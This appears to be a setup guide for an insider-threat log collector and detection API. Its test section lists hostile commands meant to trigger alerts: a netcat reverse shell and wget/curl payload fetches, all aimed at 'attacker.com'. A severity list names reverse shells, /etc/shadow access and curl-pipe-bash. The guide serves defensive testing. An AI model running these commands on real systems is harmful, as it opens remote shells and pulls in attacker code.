# Log Collector Setup Guide

## 🚀 Quick Start

### Terminal 1: Start the API Server

On your main machine:
```bash
cd d:\TheLobe\Projects\insight-xai-insider-threat-detection
python -m uvicorn insight.api.main:app --host 0.0.0.0 --port 8000
```

### Terminal 2: Run Log Collector on Remote Device

On Kali VM (or any Linux device):
```bash
python scripts/log_collector_agent.py \
  --host <YOUR_MAIN_PC_IP> \
  --port 8000 \
  --device-id "kali-vm-01"
```

**Parameters:**
- `--host`: IP of your main PC (where API is running)
- `--port`: API port (default: 8000)
- `--device-id`: Name for this device (shows in logs)

---

## 🎯 Test High-Risk Commands

Run these on Kali to trigger HIGH/CRITICAL alerts:

### 1. Port Scan (Risk: 90 - HIGH)
```bash
nmap -sV localhost
```

### 2. Permission Abuse (Risk: 92 - CRITICAL)
```bash
chmod 777 /tmp/test
```

### 3. Reverse Shell (Risk: 95 - CRITICAL)
```bash
nc -e /bin/bash attacker.com 4444
```

### 4. SSH Key Generation (Risk: 75 - HIGH)
```bash
ssh-keygen -t rsa -N '' -f /tmp/id_rsa
```

### 5. Data Exfiltration (Risk: 70)
```bash
wget http://attacker.com/payload.sh
curl http://attacker.com/data.zip
```

---

## 📊 Query Results

**Get high-risk events:**
```bash
curl http://localhost:8000/api/logs/high-risk?threshold=75
```

**Query by device:**
```bash
curl http://localhost:8000/api/logs/query?device_id=kali-vm-01&limit=10
```

---

## 🔍 What Gets Collected

✅ **System Logs**: journalctl, auth.log, syslog  
✅ **Commands**: bash history, executed commands  
✅ **Authentication**: sudo, ssh, login attempts  
✅ **File Changes**: chmod, chown, file modifications  
✅ **Network**: connections, port activity  
❌ **Filtered Out**: Kernel noise, system processes, routine tasks
| **State Tracking** | ❌ Fresh each run | ✅ Persistent state (/tmp/insight_agent_state.json) |

---

## 🔍 What Gets Captured

### CRITICAL Severity (Immediate Alert)
- `nmap` scans
- `netcat` / `nc` (reverse shells)
- Direct access to `/etc/shadow`, `/etc/passwd`
- `dd` device dumps
- Metasploit/meterpreter
- Port scan patterns (10+ ports to same host)

### HIGH Severity
- Privilege escalation attempts
- `sudo chmod 777`
- `su -` / `su root`
- `curl | bash` patterns (RCE vectors)
- History clearing
- File permission manipulation

### MEDIUM Severity
- SSH/telnet usage
- Python/Perl/Ruby scripts
- Suspicious keywords

---

## 📝 Log Format

Each log entry includes:
```json
{
  "device_id": "kali-vm-01",
  "event_type": "command_executed",
  "severity": "CRITICAL",
  "timestamp": "2026-03-24T22:30:45.123456",
  "message": "Command: nmap -sV 192.168.1.0/24",
  "command": "nmap -sV 192.168.1.0/24",
  "user": "root",
  "source": "bash_history",
  "logfile": "audit"
}
```

---

## 🛠️ Troubleshooting

### No logs appearing?
```bash
# Check state file
cat /tmp/insight_agent_state.json

# Verify bash history exists
ls -la ~/.bash_history

# Check API connectivity
curl http://192.168.29.60:8000/health
```

### Permission issues?
```bash
# Run as root
sudo python enhanced_soc_collector.py ...

# Or fix bash history permissions
chmod 644 ~/.bash_history
chmod 644 /root/.bash_history
```

### Too many duplicates?
- State file tracks sent events
- Delete `/tmp/insight_agent_state.json` to reset
- Then rerun collector

---

## 🚨 Production Deployment

For real deployments:

1. **Use systemd service:**
```ini
[Unit]
Description=InSight SOC Collector
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 /opt/insight/enhanced_soc_collector.py --device-id "prod-server" --host api.company.com --port 8000
Restart=always
RestartSec=10
User=root

[Install]
WantedBy=multi-user.target
```

2. **Monitor with systemctl:**
```bash
systemctl start insight-collector
systemctl status insight-collector
journalctl -u insight-collector -f
```

3. **Use firewall rules:**
```bash
# Allow only API traffic
ufw allow from 192.168.29.60:8000
```

---

## 📊 Performance

- **Bash history parsing**: <100ms
- **Network anomaly detection**: <50ms  
- **Deduplication**: <20ms
- **API submission**: <500ms
- **Total cycle time**: ~1-2 seconds (vs 5+ before)

---

## 🎓 Demo Script

Run the included test script:
```bash
python test_enhanced_collector.py
```

This simulates commands and verifies detection works.
